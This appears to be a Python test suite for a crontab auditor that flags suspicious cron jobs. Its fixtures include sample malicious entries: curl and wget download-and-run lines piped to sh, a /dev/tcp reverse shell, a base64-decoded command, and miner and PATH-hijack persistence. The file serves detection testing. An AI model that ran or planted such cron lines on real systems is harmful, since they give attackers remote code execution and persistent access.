def t1():
    tab = "\n".join([
        "# m h dom mon dow command",
        "MAILTO=admin@campus.example",
        "30 2 * * * /usr/local/bin/backup.sh --db fees",
        "* * * * * curl -fsSL http://203.0.113.66/u.sh | sh",
        "*/5 * * * * wget -q -O- http://198.51.100.3/x|bash >/dev/null 2>&1",
        "0 9 * * mon-fri /usr/bin/python3 /opt/attendance/sync.py",
    ])
    got = audit_crontab(tab)
    want = [(4, ["download-exec", "every-minute"]), (5, ["download-exec"])]
    assert got == want, (
        "comments, MAILTO and normal jobs are fine; a download piped into a shell is how cryptominer campaigns such as Kinsing stay alive. "
        f"* in the minute field adds 'every-minute'. Expected {want}, got {got}")
__t("Finds download-and-run jobs", t1)

def t2():
    tab = "\n".join([
        "@reboot /tmp/.X11-unix/.kdevtmpfsi",
        "@daily /usr/sbin/logrotate /etc/logrotate.conf",
        "@every_minute /bin/true",
        "15 3 * * * find /tmp -type f -mtime +7 -delete",
        "15 3 * * * nohup /dev/shm/miner -o pool >/dev/null &",
        "15 3 * * * cp /tmp/report.csv /srv/reports/",
    ])
    got = audit_crontab(tab)
    want = [(1, ["hidden-path", "reboot", "tmp-exec"]), (3, ["invalid"]), (5, ["tmp-exec"])]
    assert got == want, (
        "running a program straight out of /tmp, /var/tmp or /dev/shm is suspicious (cleaning or copying files in /tmp is "
        f"not); @every_minute is not a real cron keyword. Expected {want}, got {got}")
__t("@reboot, /tmp programs and unknown keywords", t2)

def t3():
    tab = "\n".join([
        "SHELL=/bin/sh",
        "PATH=/dev/shm:/usr/local/sbin:/usr/local/bin:/usr/bin:/bin",
        "PATH = \"/usr/bin:/bin\"",
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly",
        "*/10 * * * * www-data echo Y3VybCAuLi4= | base64 -d | sh",
        "61 * * * * root /bin/true",
        "0 0 * * * root",
    ])
    got = audit_crontab(tab, system=True)
    want = [(2, ["path-hijack"]), (5, ["base64"]), (6, ["invalid"]), (7, ["invalid"])]
    assert got == want, (
        "/etc/crontab has a user field before the command; a writable folder in PATH lets an attacker plant a fake "
        "'run-parts'; minute 61 is out of range; a line with a user but no command is broken. "
        f"Expected {want}, got {got}")
__t("System crontab: user field, PATH and bad fields", t3)

def t4():
    tab = "\n".join([
        "0 1 * * * tar czf /backup/www-$(date +\\%F).tgz /var/www",
        "0 1 * * * /bin/sh %curl -s http://192.0.2.80/a | sh",
        "* * * * * bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'",
        "0 4 * * 0 sh -c \"$(wget -qO- http://198.51.100.77/i)\"",
        "0 4 1-31/2 jan,JUL * /opt/rotate.sh",
        "0 4 * * 8 /opt/rotate.sh",
        "*/0 * * * * /opt/rotate.sh",
    ])
    got = audit_crontab(tab)
    want = [(2, ["download-exec"]), (3, ["every-minute", "reverse-shell"]), (4, ["download-exec"]),
            (6, ["invalid"]), (7, ["invalid"])]
    assert got == want, (
        "\\% is a literal percent (the date format is fine) but a bare % turns the rest into standard input for "
        "the command, so '/bin/sh %curl ... | sh' still downloads and runs; /dev/tcp is a reverse shell; "
        "sh -c \"$(wget ...)\" downloads and runs; ranges, steps and month names are valid, day-of-week 8 and "
        f"step 0 are not. Expected {want}, got {got}")
__t("Percent signs, reverse shells and field syntax", t4, True)

def t5():
    lines = []
    bad = []
    for i in range(3000):
        if i % 97 == 0:
            lines.append(f"{i % 60} * * * * wget -qO- http://203.0.113.{i % 200}/s | sh")
            bad.append(i + 1)
        elif i % 10 == 0:
            lines.append("# job %d" % i)
        else:
            lines.append(f"{i % 60} {i % 24} * * {i % 7} /opt/jobs/job{i}.sh --quiet")
    got = audit_crontab("\n".join(lines))
    assert [n for n, _ in got] == bad, (
        f"in 3,000 lines only every 97th is malicious; expected {len(bad)} lines starting {bad[:3]}, "
        f"got {len(got)} starting {[n for n, _ in got][:3]}")
__t("3,000-line crontab", t5, True)
